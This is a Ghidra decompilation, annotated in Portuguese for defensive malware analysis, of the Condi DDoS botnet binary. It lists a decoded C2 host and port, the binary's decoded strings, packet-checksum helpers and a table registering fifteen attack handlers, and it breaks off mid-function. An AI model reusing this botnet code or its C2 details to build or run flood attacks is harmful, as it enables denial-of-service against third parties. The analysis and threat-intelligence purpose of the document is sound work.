/*
 * ============================================================================
 * SYNC.X86_64 — C FINAL PARA ESTUDO E ANÁLISE
 * ============================================================================
 *
 * FINALIDADE EXCLUSIVA:
 *   Engenharia reversa, análise de malware, threat intelligence, ensino,
 *   documentação defensiva e criação de indicadores de comprometimento.
 *
 * AVISO DE SEGURANÇA:
 *   - Não execute este material.
 *   - Não o conecte a redes reais.
 *   - Não trate esta saída como o fonte original do autor.
 *   - Esta é uma representação decompilada, com nomes analíticos.
 *
 * CRITÉRIO DE FIDELIDADE:
 *   - todas as funções e corpos presentes na exportação original do Ghidra
 *     permanecem neste arquivo;
 *   - nenhuma chamada de rede, processo ou sinal presente foi apagada;
 *   - nenhuma função ausente foi inventada;
 *   - funções e variáveis receberam nomes somente quando havia evidência;
 *   - fatos da .data e .rodata abaixo foram extraídos novamente do ELF.
 *
 * LIMITAÇÃO ESSENCIAL:
 *   Os quinze destinos da tabela de ataques foram exportados como LAB/undefined,
 *   não como corpos completos de função. Portanto, os endereços são preservados,
 *   mas os corpos ausentes não podem ser reconstruídos honestamente a partir
 *   desta exportação. O handler 0x0040660c foi analisado separadamente como
 *   rotina UDP/FiveM-like.
 *
 * BINÁRIO VALIDADO:
 *   Arquivo: sync.x86_64
 *   SHA-256: 2df09bfb9a61837bdc68cd2c895e4802deb2148198d76e4b5988bc90c01980c4
 *   Formato: ELF 64-bit LSB, x86-64, estático, stripped
 *
 * SEÇÕES:
 *   .rodata: VA 0x0041cf60, file offset 0x0001cf60,
 *            size 0x2f21
 *   .data:   VA 0x00520040, file offset 0x00020040,
 *            size 0x8d68
 *   .bss:    VA 0x00528dc0, size 0x134d8
 * ============================================================================
 */

#include <stdint.h>
#include <stddef.h>
#include <stdbool.h>
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <unistd.h>
#include <signal.h>
#include <fcntl.h>
#include <errno.h>
#include <time.h>
#include <dirent.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/select.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/stat.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <netinet/udp.h>

/*
 * ============================================================================
 * EVIDÊNCIAS EXTRAÍDAS DIRETAMENTE DO ELF
 * ============================================================================
 *
 * Estes objetos são auxiliares de análise. Eles não substituem os símbolos
 * DAT_* da descompilação e não alteram o fluxo original abaixo.
 */

/* Virtual address: 0x00520080; length: 0x42. */
static const uint8_t ANALYST_RAW_SBOX_FROM[0x42] = {
    0x14, 0x15, 0x0a, 0x1d, 0x1f, 0x08, 0x0e, 0x00, 0x01, 0x17, 0x1a, 0x03,
    0x0b, 0x09, 0x16, 0x12, 0x1e, 0x10, 0x0c, 0x0d, 0x18, 0x1b, 0x0f, 0x11,
    0x1c, 0x13, 0x2d, 0x3f, 0x28, 0x36, 0x34, 0x38, 0x3c, 0x3a, 0x31, 0x35,
    0x20, 0x37, 0x2c, 0x3d, 0x2e, 0x2f, 0x33, 0x2b, 0x21, 0x30, 0x3e, 0x32,
    0x23, 0x2a, 0x3b, 0x29, 0x6e, 0x61, 0x60, 0x69, 0x6b, 0x6c, 0x6d, 0x68,
    0x6f, 0x6a, 0x64, 0x19, 0x07, 0x7d,
};

/* Virtual address: 0x005200e0; length: 0x42. */
static const uint8_t ANALYST_RAW_SBOX_TO[0x42] = {
    0x18, 0x1b, 0x1a, 0x1d, 0x1c, 0x1f, 0x1e, 0x11, 0x10, 0x13, 0x12, 0x15,
    0x14, 0x17, 0x16, 0x09, 0x08, 0x0b, 0x0a, 0x0d, 0x0c, 0x0f, 0x0e, 0x01,
    0x00, 0x03, 0x38, 0x3b, 0x3a, 0x3d, 0x3c, 0x3f, 0x3e, 0x31, 0x30, 0x33,
    0x32, 0x35, 0x34, 0x37, 0x36, 0x29, 0x28, 0x2b, 0x2a, 0x2d, 0x2c, 0x2f,
    0x2e, 0x21, 0x20, 0x23, 0x69, 0x68, 0x6b, 0x6a, 0x6d, 0x6c, 0x6f, 0x6e,
    0x61, 0x60, 0x77, 0x76, 0x79, 0x74,
};

/* Virtual address: 0x00520080; length: 0x42. */
static const uint8_t ANALYST_DECODED_SBOX_FROM[0x42] = {
    0x4d, 0x4c, 0x53, 0x44, 0x46, 0x51, 0x57, 0x59, 0x58, 0x4e, 0x43, 0x5a,
    0x52, 0x50, 0x4f, 0x4b, 0x47, 0x49, 0x55, 0x54, 0x41, 0x42, 0x56, 0x48,
    0x45, 0x4a, 0x74, 0x66, 0x71, 0x6f, 0x6d, 0x61, 0x65, 0x63, 0x68, 0x6c,
    0x79, 0x6e, 0x75, 0x64, 0x77, 0x76, 0x6a, 0x72, 0x78, 0x69, 0x67, 0x6b,
    0x7a, 0x73, 0x62, 0x70, 0x37, 0x38, 0x39, 0x30, 0x32, 0x35, 0x34, 0x31,
    0x36, 0x33, 0x3d, 0x40, 0x5e, 0x24,
};
/* Decoded: MLSDFQWYXNCZRPOKGIUTABVHEJtfqomaechlynudwvjrxigkzsbp7890254163=@^$ */

/* Virtual address: 0x005200e0; length: 0x42. */
static const uint8_t ANALYST_DECODED_SBOX_TO[0x42] = {
    0x41, 0x42, 0x43, 0x44, 0x45, 0x46, 0x47, 0x48, 0x49, 0x4a, 0x4b, 0x4c,
    0x4d, 0x4e, 0x4f, 0x50, 0x51, 0x52, 0x53, 0x54, 0x55, 0x56, 0x57, 0x58,
    0x59, 0x5a, 0x61, 0x62, 0x63, 0x64, 0x65, 0x66, 0x67, 0x68, 0x69, 0x6a,
    0x6b, 0x6c, 0x6d, 0x6e, 0x6f, 0x70, 0x71, 0x72, 0x73, 0x74, 0x75, 0x76,
    0x77, 0x78, 0x79, 0x7a, 0x30, 0x31, 0x32, 0x33, 0x34, 0x35, 0x36, 0x37,
    0x38, 0x39, 0x2e, 0x2f, 0x20, 0x2d,
};
/* Decoded: ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789./ - */

/* Virtual address: 0x0041dc50; length: 0x13. */
static const uint8_t ANALYST_ENCRYPTED_C2_HOST[0x13] = {
    0x2c, 0x27, 0x3a, 0x36, 0x2a, 0x2d, 0x31, 0x36, 0x2b, 0x2c, 0x25, 0x6c,
    0x27, 0x37, 0x6c, 0x2d, 0x30, 0x25, 0x00,
};

static const char ANALYST_DECODED_C2_HOST[] = "nexthosting.eu.orgB";
static const uint16_t ANALYST_C2_PORT = 1222;

typedef struct analyst_decoded_entry {
    uint8_t id;
    const char *decoded;
    const char *origin;
} analyst_decoded_entry_t;

static const analyst_decoded_entry_t ANALYST_DECODED_STRING_TABLE[] = {
    {0x00, "dnsresolve.socialgains.cf", "literal in code"},
    {0x01, "<UNRESOLVED: raw non-ASCII entry>", "raw bytes at 0x0041db12; decoding unresolved"},
    {0x02, "/proc/self/exe", "raw bytes at 0x0041db26"},
    {0x03, "/proc/", "literal in code"},
    {0x04, "/maps", "literal in code"},
    {0x05, "/exe", "raw bytes at 0x0041db30"},
    {0x06, "/comm", "literal in code"},
    {0x07, "/cwd", "raw bytes at 0x0041db48"},
    {0x08, "/var/tmp", "literal in code"},
    {0x09, "/var", "raw bytes at 0x0041db56"},
    {0x0a, "pizza", "literal in code"},
    {0x0b, "dongs", "literal in code"},
    {0x0c, "helperOfHelping", "literal in code"},
    {0x0d, "slave", "literal in code"},
    {0x0e, "farted", "literal in code"},
    {0x0f, "lolfgt", "literal in code"},
    {0x10, "wolfexecbin", "literal in code"},
    {0x11, "telneton", "literal in code"},
    {0x12, "PLSDIE", "literal in code"},
    {0x13, "POST /cdn-cgi/", "literal in code"},
    {0x14, "/proc/net/tcp", "literal in code"},
    {0x15, "GET / HTTP/1.0", "literal in code"},
    {0x16, "uc-httpd 1.0.0", "literal in code"},
    {0x17, "Condi botnet version 7.2 made by zxcr9999", "literal in code"},
    {0x18, "/fd", "raw bytes at 0x0041dc0c"},
    {0x1a, "/tmp/file.lck", "literal in code"},
};

/*
 * Entradas confirmadas mais relevantes:
 *
 *   0x00  dnsresolve.socialgains.cf       — entrada interna/legada
 *   0x02  /proc/self/exe
 *   0x03  /proc/
 *   0x04  /maps
 *   0x05  /exe
 *   0x06  /comm
 *   0x07  /cwd
 *   0x08  /var/tmp
 *   0x09  /var
 *   0x0a  pizza
 *   0x0b  dongs
 *   0x0c  helperOfHelping
 *   0x0d  slave
 *   0x0e  farted
 *   0x0f  lolfgt
 *   0x10  wolfexecbin
 *   0x11  telneton
 *   0x12  PLSDIE
 *   0x13  POST /cdn-cgi/
 *   0x14  /proc/net/tcp
 *   0x15  GET / HTTP/1.0
 *   0x16  uc-httpd 1.0.0
 *   0x17  Condi botnet version 7.2 made by zxcr9999
 *   0x18  /fd
 *   0x1a  /tmp/file.lck
 *
 * O host utilizado no fluxo principal é decodificado separadamente com
 * XOR 0x42:
 *
 *   nexthosting.eu.orgB:1222
 */

/*
 * ============================================================================
 * EXPORTAÇÃO COMPLETA DO GHIDRA, ANOTADA E RENOMEADA
 * ============================================================================
 *
 * Abaixo começa a exportação integral. Ela continua não sendo uma unidade
 * compilável confiável: protótipos, tipos e limites de função foram parcialmente
 * perdidos pelo stripping e pela descompilação.
 */

typedef unsigned char   undefined;

typedef unsigned char    byte;
typedef unsigned int    dword;
typedef unsigned long    qword;
typedef unsigned char    undefined1;
typedef unsigned short    undefined2;
typedef unsigned int    undefined4;
typedef unsigned long    undefined8;
typedef unsigned short    word;
typedef enum Elf_ProgramHeaderType {
    PT_NULL=0,
    PT_LOAD=1,
    PT_DYNAMIC=2,
    PT_INTERP=3,
    PT_NOTE=4,
    PT_SHLIB=5,
    PT_PHDR=6,
    PT_TLS=7,
    PT_GNU_EH_FRAME=1685382480,
    PT_GNU_STACK=1685382481,
    PT_GNU_RELRO=1685382482
} Elf_ProgramHeaderType;

typedef struct Elf64_Shdr Elf64_Shdr, *PElf64_Shdr;

typedef enum Elf_SectionHeaderType {
    SHT_NULL=0,
    SHT_PROGBITS=1,
    SHT_SYMTAB=2,
    SHT_STRTAB=3,
    SHT_RELA=4,
    SHT_HASH=5,
    SHT_DYNAMIC=6,
    SHT_NOTE=7,
    SHT_NOBITS=8,
    SHT_REL=9,
    SHT_SHLIB=10,
    SHT_DYNSYM=11,
    SHT_INIT_ARRAY=14,
    SHT_FINI_ARRAY=15,
    SHT_PREINIT_ARRAY=16,
    SHT_GROUP=17,
    SHT_SYMTAB_SHNDX=18,
    SHT_ANDROID_REL=1610612737,
    SHT_ANDROID_RELA=1610612738,
    SHT_GNU_ATTRIBUTES=1879048181,
    SHT_GNU_HASH=1879048182,
    SHT_GNU_LIBLIST=1879048183,
    SHT_CHECKSUM=1879048184,
    SHT_SUNW_move=1879048186,
    SHT_SUNW_COMDAT=1879048187,
    SHT_SUNW_syminfo=1879048188,
    SHT_GNU_verdef=1879048189,
    SHT_GNU_verneed=1879048190,
    SHT_GNU_versym=1879048191
} Elf_SectionHeaderType;

struct Elf64_Shdr {
    dword sh_name;
    enum Elf_SectionHeaderType sh_type;
    qword sh_flags;
    qword sh_addr;
    qword sh_offset;
    qword sh_size;
    dword sh_link;
    dword sh_info;
    qword sh_addralign;
    qword sh_entsize;
};

typedef struct Elf64_Phdr Elf64_Phdr, *PElf64_Phdr;

struct Elf64_Phdr {
    enum Elf_ProgramHeaderType p_type;
    dword p_flags;
    qword p_offset;
    qword p_vaddr;
    qword p_paddr;
    qword p_filesz;
    qword p_memsz;
    qword p_align;
};

typedef struct Elf64_Ehdr Elf64_Ehdr, *PElf64_Ehdr;

struct Elf64_Ehdr {
    byte e_ident_magic_num;
    char e_ident_magic_str[3];
    byte e_ident_class;
    byte e_ident_data;
    byte e_ident_version;
    byte e_ident_osabi;
    byte e_ident_abiversion;
    byte e_ident_pad[7];
    word e_type;
    word e_machine;
    dword e_version;
    qword e_entry;
    qword e_phoff;
    qword e_shoff;
    dword e_flags;
    word e_ehsize;
    word e_phentsize;
    word e_phnum;
    word e_shentsize;
    word e_shnum;
    word e_shstrndx;
};



char DAT_00528dc0;
undefined *PTR_DAT_00520048;
undefined8 DAT_00520028;
undefined LAB_004000e8;
undefined LAB_0041cf48;
undefined malware_main;
undefined1 g_command_table_id_base;
undefined8 g_command_table_handler_base;
undefined attack_handler_id_0f_at_00400ada;
undefined attack_handler_id_03_at_0040145b;
undefined attack_handler_id_0c_at_00402b67;
undefined attack_handler_id_0a_at_00403517;
undefined attack_handler_id_09_at_00403eba;
undefined attack_handler_id_08_at_00404720;
undefined attack_handler_id_07_at_00404d57;
undefined attack_handler_id_05_at_00405221;
undefined attack_handler_id_06_at_004059ad;
undefined attack_handler_id_0e_at_00406195;
undefined attack_handler_id_0b_fivem_at_0040660c;
undefined attack_handler_id_0d_at_00406b3d;
undefined attack_handler_id_04_at_0040788d;
undefined attack_handler_id_02_at_0040862c;
undefined attack_handler_id_01_at_00409a98;
undefined g_running_job_pid_base;
undefined g_running_job_started_at_base;
undefined g_running_job_duration_base;
undefined g_running_job_command_id_base;
undefined1 g_running_job_active_base;
undefined g_running_job_identifier_base;
undefined DAT_00528e38;
undefined DAT_00528e3c;
uint DAT_0052f600;
uint DAT_00537740;
undefined4 DAT_0053b764;
uint DAT_0053b760;
undefined DAT_00520068;
undefined DAT_00520058;
undefined8 DAT_0052f740;
undefined4 g_active_command_pid_base;
undefined8 g_active_command_started_at_base;
undefined2 g_active_command_duration_base;
undefined1 g_active_command_id_base;
undefined1 g_active_command_in_use_base;
undefined4 g_active_command_tag_base;
undefined2 DAT_00528efc;
undefined4 DAT_0041da80;
undefined DAT_0053b788;
undefined1 DAT_00520080;
undefined1 DAT_005200e0;
undefined DAT_0053b780;
undefined DAT_0053b790;
undefined DAT_0041db12;
undefined DAT_0041db26;
undefined DAT_0041db30;
undefined DAT_0041db48;
undefined DAT_0041dc0c;
undefined DAT_0041db56;
undefined DAT_00528fa0;
undefined DAT_0041d1cd;
int g_c2_socket_fd;
undefined1 g_c2_authenticated;
undefined4 g_c2_connection_state;
undefined DAT_00528fd0;
int g_c2_failure_count;
int g_c2_retry_delay_seconds;
undefined4 g_local_ipv4_address;
uint g_c2_connection_state;
int g_c2_hostname_decoded;
undefined DAT_00528fc8;
long g_c2_connect_started_time;
undefined4 g_c2_failure_count;
undefined4 g_c2_port_storage;
undefined LAB_0040b3a2;
undefined1 DAT_0041dc50;
undefined1 g_decoded_c2_hostname;
uint g_rng_state_a;
uint g_rng_state_d;
undefined4 g_rng_state_b;
uint g_rng_state_c;
undefined DAT_0041dca0;
undefined4 g_rng_state_a;
uint g_rng_state_b;
undefined1 *DAT_0052d2d8;
undefined1 *DAT_0052d2e0;
undefined1 *DAT_0052d2e8;
int DAT_0053b9d8;
pointer PTR_LOOP_00528160;
undefined DAT_00528460;
int DAT_0052876c;
uint DAT_0053b9dc;
undefined DAT_0053b9e8;
undefined *PTR_LOOP_00528760;
int DAT_00528768;
undefined LAB_0040c89e;
undefined DAT_00520140;
pointer PTR_LOOP_00520150;
int DAT_0052848c;
undefined4 DAT_00528488;
int DAT_00529030;
int DAT_00529034;
undefined4 DAT_00528768;
int DAT_0053b9f0;
int DAT_00528774;
int DAT_00528140;
undefined DAT_00520158;
undefined4 DAT_0052876c;
undefined *PTR_DAT_005284e0;
undefined DAT_005284f0;
uint DAT_00528770;
undefined4 DAT_00529034;
undefined4 DAT_0052d2f0;
uint DAT_0052d2f4;
long DAT_0052d2d8;
undefined4 DAT_0053b9d8;
long DAT_00529038;
undefined4 DAT_0053b9dc;
long DAT_0052f3c8;
undefined DAT_005284e8;
undefined DAT_005284f8;
undefined FUN_0040cd97;
undefined *PTR_DAT_00528490;
undefined8 DAT_00529068;
undefined8 DAT_00529070;
undefined8 DAT_00529078;
undefined DAT_00528b60;
undefined DAT_00529040;
int DAT_00528770;
undefined LAB_0040deba;
undefined LAB_0040df25;
undefined DAT_00529080;
undefined DAT_0040de74;
undefined4 DAT_00528770;
undefined DAT_005292a8;
undefined8 *DAT_0052d2c8;
undefined DAT_0052d2d0;
long *DAT_0052d2c8;
undefined8 DAT_00520180;
undefined8 DAT_0052d2e0;
undefined8 DAT_0052d2e8;
undefined4 DAT_0053b9f8;
undefined DAT_0052d36c;
undefined DAT_0052d370;
ulong DAT_0052d2d8;
undefined4 DAT_00528188;
undefined *PTR_DAT_00528948;
undefined *PTR_DAT_005281e0;
undefined *PTR_DAT_005281f0;
undefined4 DAT_005289c8;
undefined DAT_0040f353;
undefined LAB_0040f4e6;
undefined LAB_0040facf;
undefined LAB_0040fb51;
undefined4 *DAT_0052d2f8;
long DAT_0052d2e0;
undefined FUN_0040d732;
long DAT_0052d2e8;
int DAT_0053b9f4;
int DAT_00528404;
undefined DAT_00528408;
undefined DAT_00528718;
undefined DAT_00528710;
undefined DAT_00528480;
int DAT_00528488;
int DAT_0053b9f8;
undefined FUN_0040d048;
undefined8 DAT_0052d2f8;
undefined LAB_004102b8;
int DAT_0052d368;
undefined DAT_0052d320;
undefined DAT_0052d350;
uint DAT_0052d368;
undefined FUN_00410b83;
undefined FUN_00410c99;
ulong DAT_0052f3c8;
undefined FUN_0041082d;
undefined *PTR_DAT_00528930;
undefined DAT_0041f968;
undefined DAT_0041f96a;
undefined LAB_00411aac;
undefined LAB_00411b44;
undefined LAB_00411bcf;
undefined4 DAT_005289e0;
undefined4 DAT_00528a60;
undefined DAT_0041dd40;
undefined DAT_00528960;
undefined DAT_005289a0;
undefined LAB_00411ed0;
undefined DAT_0041dd75;
undefined DAT_0041dd81;
undefined DAT_0041de00;
undefined DAT_0041de18;
undefined *PTR_DAT_00528d18;
undefined UNK_0041ddb0;
undefined UNK_0041ddc0;
undefined *PTR_DAT_00528928;
undefined *PTR_DAT_00528d28;
undefined DAT_0053ba00;
undefined8 DAT_0053ba80;
undefined8 DAT_0053bae0;
int DAT_0053c124;
ulong DAT_0053c110;
int DAT_0053c118;
int DAT_0053c11c;
ulong DAT_0053c148;
int DAT_0053c120;
ulong DAT_0053c130;
ulong DAT_0053c138;
ulong DAT_0053c150;
long DAT_0053c108;
uint DAT_0053c128;
ulong DAT_0053c140;
undefined8 DAT_0053c100;
undefined *DAT_0053bb08;
undefined *DAT_0053bae8;
undefined *DAT_0053bb00;
undefined DAT_0053ba88;
undefined DAT_0053baf0;
undefined DAT_0053baf8;
undefined DAT_0053c0f0;
undefined8 *DAT_0053bae0;
undefined8 *DAT_0053bb00;
ulong DAT_0053c100;
undefined8 DAT_0053c108;
long DAT_0053c130;
int DAT_0052f3a0;
undefined DAT_00528ba0;
undefined DAT_00528be0;
undefined *PTR_DAT_00528c20;
undefined DAT_0041e9a0;
undefined DAT_0041e9b4;
undefined DAT_0041e9c8;
undefined DAT_0041e9cb;
undefined DAT_0041e9d0;
undefined *DAT_0052f3a8;
undefined DAT_00528ce0;
undefined8 DAT_0052f3c0;
undefined DAT_0052f3b0;
undefined *DAT_0052f3d0;
undefined *DAT_0052f3d8;
undefined8 DAT_00520000;
int DAT_0052f3e0;
undefined8 DAT_0052f3c8;
undefined8 DAT_0052f3d8;
undefined DAT_0052f3b8;
ulong *DAT_0052f3c0;
undefined8 DAT_0052f3d0;
undefined *PTR_DAT_00528d08;
undefined DAT_0052f420;
undefined4 DAT_0052f400;
undefined FUN_004157d0;
undefined DAT_0053c1f8;
undefined DAT_0053c220;
undefined DAT_0053c200;
undefined DAT_0053c160;
undefined8 DAT_00520040;
long DAT_0052f5a8;
undefined UNK_0041f4c0;
undefined DAT_0041f4c3;
undefined DAT_0041f4d0;
undefined UNK_0041f4e0;
undefined *PTR_FUN_00528d40;
undefined4 DAT_0053c1e0;
int DAT_0052f568;
undefined DAT_0052f540;
undefined DAT_0052f570;
undefined LAB_00418a61;
undefined FUN_00417ac0;
undefined DAT_0041f6c0;
undefined DAT_0041f761;
undefined DAT_0052f588;
undefined *PTR_LAB_0041f780;
undefined4 DAT_0053c278;
undefined DAT_00528d80;
undefined DAT_0053c260;
long DAT_0053c138;
int DAT_0052f590;
int DAT_0052f5a0;
long DAT_0052f598;
undefined1 *DAT_0052f3a8;
undefined LAB_00419818;
undefined DAT_0053c228;
undefined DAT_0053c230;
undefined8 DAT_0052f5a8;
undefined *PTR_LAB_0041f820;
undefined FUN_004188b2;
ushort DAT_0052f5b0;
undefined LAB_00418b13;
int DAT_0052f5b4;
int DAT_0052f5e8;
ushort DAT_00528d70;
int DAT_0053c27c;
undefined DAT_0052f5c0;
undefined DAT_0053c240;
int DAT_0053c278;
int DAT_0052d380;
int DAT_0052d384;
pointer PTR_DAT_00528948;
int DAT_005289c8;
undefined4 DAT_0041fbc0;
undefined4 DAT_0041fbc4;
undefined DAT_0041f966;
undefined DAT_0041f96b;
undefined4 DAT_0041faa0;
undefined4 DAT_0041faa4;
undefined LAB_0041c97b;
pointer PTR_FUN_00520008;

// WARNING: Removing unreachable block (ram,0x00400136)

void FUN_00400100(void)

{
  code *pcVar1;
  
  if (DAT_00528dc0 == '\0') {
    while (pcVar1 = *(code **)PTR_DAT_00520048, pcVar1 != (code *)0x0) {
      PTR_DAT_00520048 = PTR_DAT_00520048 + 8;
      (*pcVar1)();
    }
    DAT_00528dc0 = '\x01';
  }
  return;
}



// WARNING: Removing unreachable block (ram,0x0040015e)
// WARNING: Removing unreachable block (ram,0x00400181)

void FUN_00400150(void)

{
  return;
}



void processEntry entry(undefined8 param_1,undefined8 param_2)

{
  undefined1 auStack_8 [8];
  
  FUN_004155e6(malware_main,param_2,&stack0x00000008,&LAB_004000e8,&LAB_0041cf48,param_1,auStack_8);
  do {
                    // WARNING: Do nothing block with infinite loop
  } while( true );
}




/* =====================================================================
 * 0x004001c0 — internet_checksum
 * Confiança: CONFIRMED
 * Internet checksum de 16 bits.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

uint internet_checksum(ushort *words,int remaining_bytes)

{
  ushort current_word;
  uint checksum_sum;
  
  checksum_sum = 0;
  for (; 1 < remaining_bytes; remaining_bytes = remaining_bytes + -2) {
    current_word = *words;
    words = words + 1;
    checksum_sum = checksum_sum + current_word;
  }
  if (remaining_bytes == 1) {
    checksum_sum = checksum_sum + (byte)*words;
  }
  for (; checksum_sum >> 0x10 != 0; checksum_sum = (checksum_sum & 0xffff) + (checksum_sum >> 0x10)) {
  }
  return ~checksum_sum & 0xffff;
}






/* =====================================================================
 * 0x00400202 — ipv4_header_checksum_wrapper
 * Confiança: INFERRED
 * Wrapper cujo protótipo foi perdido pelo Ghidra.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

undefined2 ipv4_header_checksum_wrapper(void)

{
  undefined2 uVar1;
  
  uVar1 = internet_checksum();
  return uVar1;
}






/* =====================================================================
 * 0x0040020b — ipv4_udp_checksum
 * Confiança: CONFIRMED
 * Checksum UDP usando pseudo-cabeçalho IPv4.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

undefined2 ipv4_udp_checksum(long ipv4_header,undefined1 *udp_segment,int udp_length)

{
  int padded_total_length;
  undefined8 *checksum_words;
  long dynamic_stack_offset;
  undefined8 source_and_destination_addresses;
  undefined2 checksum;
  long bytes_remaining;
  undefined8 *zero_cursor;
  undefined1 *copy_destination;
  undefined8 dynamic_stack_anchor [3];
  undefined4 pseudo_header_tail_storage;
  undefined1 udp_segment_storage [28];
  undefined4 source_address;
  undefined4 destination_address;
  undefined4 udp_pseudo_header_tail;
  
  if ((ipv4_header == 0 || udp_segment == (undefined1 *)0x0) || (udp_length < 1)) {
    checksum = 0;
  }
  else {
    source_address = *(undefined4 *)(ipv4_header + 0xc);
    destination_address = *(undefined4 *)(ipv4_header + 0x10);
    source_and_destination_addresses = *(undefined8 *)(ipv4_header + 0xc);
    udp_pseudo_header_tail = CONCAT22((ushort)udp_length >> 8 | (ushort)udp_length << 8,0x1100);
    padded_total_length = udp_length + 0xc + (udp_length + 0xc) % 2;
    bytes_remaining = (long)padded_total_length;
    dynamic_stack_offset = -(bytes_remaining + 0x1eU & 0xfffffffffffffff0);
    checksum_words = (undefined8 *)((long)dynamic_stack_anchor + dynamic_stack_offset + 0x10);
    zero_cursor = checksum_words;
    for (; bytes_remaining != 0; bytes_remaining = bytes_remaining + -1) {
      *(undefined1 *)zero_cursor = 0;
      zero_cursor = (undefined8 *)((long)zero_cursor + 1);
    }
    *checksum_words = source_and_destination_addresses;
    *(undefined4 *)((long)&pseudo_header_tail_storage + dynamic_stack_offset) = udp_pseudo_header_tail;
    copy_destination = udp_segment_storage + dynamic_stack_offset;
    for (bytes_remaining = (long)udp_length; bytes_remaining != 0; bytes_remaining = bytes_remaining + -1) {
      *copy_destination = *udp_segment;
      udp_segment = udp_segment + 1;
      copy_destination = copy_destination + 1;
    }
    *(undefined8 *)((long)dynamic_stack_anchor + dynamic_stack_offset) = 0x4002b2;
    checksum = internet_checksum(checksum_words,padded_total_length);
  }
  return checksum;
}






/* =====================================================================
 * 0x004002c2 — ipv4_tcp_checksum
 * Confiança: CONFIRMED
 * Checksum TCP usando pseudo-cabeçalho IPv4.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

undefined2 ipv4_tcp_checksum(long ipv4_header,undefined1 *tcp_segment,int tcp_length)

{
  int padded_total_length;
  undefined8 *checksum_words;
  long dynamic_stack_offset;
  undefined8 source_and_destination_addresses;
  undefined2 checksum;
  long bytes_remaining;
  undefined8 *zero_cursor;
  undefined1 *copy_destination;
  undefined8 dynamic_stack_anchor [3];
  undefined4 pseudo_header_tail_storage;
  undefined1 tcp_segment_storage [28];
  undefined4 source_address;
  undefined4 destination_address;
  undefined4 tcp_pseudo_header_tail;
  
  if ((ipv4_header == 0 || tcp_segment == (undefined1 *)0x0) || (tcp_length < 1)) {
    checksum = 0;
  }
  else {
    source_address = *(undefined4 *)(ipv4_header + 0xc);
    destination_address = *(undefined4 *)(ipv4_header + 0x10);
    source_and_destination_addresses = *(undefined8 *)(ipv4_header + 0xc);
    tcp_pseudo_header_tail = CONCAT22((ushort)tcp_length >> 8 | (ushort)tcp_length << 8,0x600);
    padded_total_length = tcp_length + 0xc + (tcp_length + 0xc) % 2;
    bytes_remaining = (long)padded_total_length;
    dynamic_stack_offset = -(bytes_remaining + 0x1eU & 0xfffffffffffffff0);
    checksum_words = (undefined8 *)((long)dynamic_stack_anchor + dynamic_stack_offset + 0x10);
    zero_cursor = checksum_words;
    for (; bytes_remaining != 0; bytes_remaining = bytes_remaining + -1) {
      *(undefined1 *)zero_cursor = 0;
      zero_cursor = (undefined8 *)((long)zero_cursor + 1);
    }
    *checksum_words = source_and_destination_addresses;
    *(undefined4 *)((long)&pseudo_header_tail_storage + dynamic_stack_offset) = tcp_pseudo_header_tail;
    copy_destination = tcp_segment_storage + dynamic_stack_offset;
    for (bytes_remaining = (long)tcp_length; bytes_remaining != 0; bytes_remaining = bytes_remaining + -1) {
      *copy_destination = *tcp_segment;
      tcp_segment = tcp_segment + 1;
      copy_destination = copy_destination + 1;
    }
    *(undefined8 *)((long)dynamic_stack_anchor + dynamic_stack_offset) = 0x400369;
    checksum = internet_checksum(checksum_words,padded_total_length);
  }
  return checksum;
}






/* =====================================================================
 * 0x004003b1 — register_attack_handler
 * Confiança: CONFIRMED
 * Registra ID e ponteiro do handler na tabela global.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void register_attack_handler(byte command_id,undefined8 handler_address)

{
  if ((byte)(command_id - 1) < 0x10) {
    (&g_command_table_id_base)[(ulong)command_id * 0x10] = command_id;
    (&g_command_table_handler_base)[(ulong)command_id * 2] = handler_address;
  }
  return;
}






/* =====================================================================
 * 0x004003d1 — initialize_attack_handlers
 * Confiança: CONFIRMED
 * Registra os IDs 0x01 a 0x0f.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void initialize_attack_handlers(void)

{
  FUN_00412ec0(&g_running_job_pid_base,0,0xa0);
  register_attack_handler(1,&attack_handler_id_01_at_00409a98);
  register_attack_handler(2,&attack_handler_id_02_at_0040862c);
  register_attack_handler(3,&attack_handler_id_03_at_0040145b);
  register_attack_handler(4,&attack_handler_id_04_at_0040788d);
  register_attack_handler(5,&attack_handler_id_05_at_00405221);
  register_attack_handler(6,&attack_handler_id_06_at_004059ad);
  register_attack_handler(7,&attack_handler_id_07_at_00404d57);
  register_attack_handler(8,&attack_handler_id_08_at_00404720);
  register_attack_handler(9,&attack_handler_id_09_at_00403eba);
  register_attack_handler(0xb,&attack_handler_id_0b_fivem_at_0040660c);
  register_attack_handler(0xe,&attack_handler_id_0e_at_00406195);
  register_attack_handler(0xd,&attack_handler_id_0d_at_00406b3d);
  register_attack_handler(0xc,&attack_handler_id_0c_at_00402b67);
  register_attack_handler(10,&attack_handler_id_0a_at_00403517);
  register_attack_handler(0xf,&attack_handler_id_0f_at_00400ada);
  return;
}






/* =====================================================================
 * 0x004004c8 — terminate_running_job_slot
 * Confiança: CONFIRMED
 * Mata e limpa uma das cinco entradas de jobs ativos.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void terminate_running_job_slot(uint slot_index)

{
  long slot_offset;
  
  if ((slot_index < 5) && (slot_offset = (long)(int)slot_index * 0x20, (&g_running_job_active_base)[slot_offset] != '\0')) {
    if (0 < *(int *)(&g_running_job_pid_base + slot_offset)) {
      FUN_004138bc(*(int *)(&g_running_job_pid_base + slot_offset),9);
      FUN_0040ed8f(-*(int *)(&g_running_job_pid_base + slot_offset),0,0);
    }
    *(undefined4 *)(&g_running_job_pid_base + slot_offset) = 0;
